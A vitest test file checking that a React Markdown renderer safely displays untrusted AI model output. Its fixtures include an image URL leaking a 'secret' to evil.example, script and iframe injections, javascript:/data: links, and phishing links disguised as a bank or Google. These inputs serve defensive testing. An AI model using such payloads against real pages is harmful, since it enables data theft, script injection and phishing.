import { describe, it, expect } from 'vitest'
import { createElement } from 'react'
import { renderToStaticMarkup } from 'react-dom/server'
import { Markdown } from '@/components/ui/Markdown'

const html = (text: string) => renderToStaticMarkup(createElement(Markdown, { text }))

// Model output is untrusted text (anyone can try to make a model say anything). The renderer must never turn it into
// markup, images or script, and must show where a link really goes.
describe('model output rendering', () => {
  it('never produces an image, so output cannot make the browser fetch anything by itself', () => {
    for (const t of ['![x](https://evil.example/a.png)', '![](https://evil.example/pixel.gif?leak=secret)', '<img src="https://evil.example/a.png">', '![x](data:image/svg+xml;base64,PHN2Zz4=)']) {
      expect(html(t)).not.toMatch(/<img|<svg|<picture|<source|<video|<audio|<iframe/i)
    }
  })

  it('escapes raw HTML and script as plain text', () => {
    const out = html('<script>alert(1)</script> <b onclick="x()">hi</b> <iframe src=x></iframe> <a href="javascript:alert(1)">z</a>')
    expect(out).not.toMatch(/<script|<iframe|<b[ >]/i) // (the words "onclick=" may appear, but only as escaped text)
    expect(out).toContain('&lt;script&gt;')
    expect(out).toContain('&lt;b onclick=')
  })

  it('does not link javascript: or data: addresses', () => {
    const out = html('[click](javascript:alert(1)) [and](data:text/html;base64,PHNjcmlwdD4=) [vb](vbscript:x)')
    expect(out).not.toMatch(/href="(javascript|data|vbscript):/i)
  })

  it('an http(s) link is shown with its real host next to the words, the full address in the tooltip, and a safe rel', () => {
    const out = html('[Your bank](https://login.evil.example/phish?x=1)')
    expect(out).toContain('>Your bank</a>')
    expect(out).toContain('(login.evil.example)')
    expect(out).toContain('title="https://login.evil.example/phish?x=1"')
    expect(out).toMatch(/rel="noopener noreferrer nofollow ugc"/)
    expect(out).toContain('target="_blank"')
  })

  it('a link whose words claim another site still shows the true host', () => {
    const out = html('[https://accounts.google.com](https://evil.example/login)')
    expect(out).toContain('(evil.example)')
  })

  it('markdown in headings, lists and code still renders normally', () => {
    const out = html('# Title\n\n- one\n- **two**\n\n```js\nconst a = 1\n```')
    expect(out).toContain('<h1>')
    expect(out).toContain('<li>')
    expect(out).toContain('<strong>two</strong>')
    expect(out).toContain('<code>const a = 1</code>')
  })
})
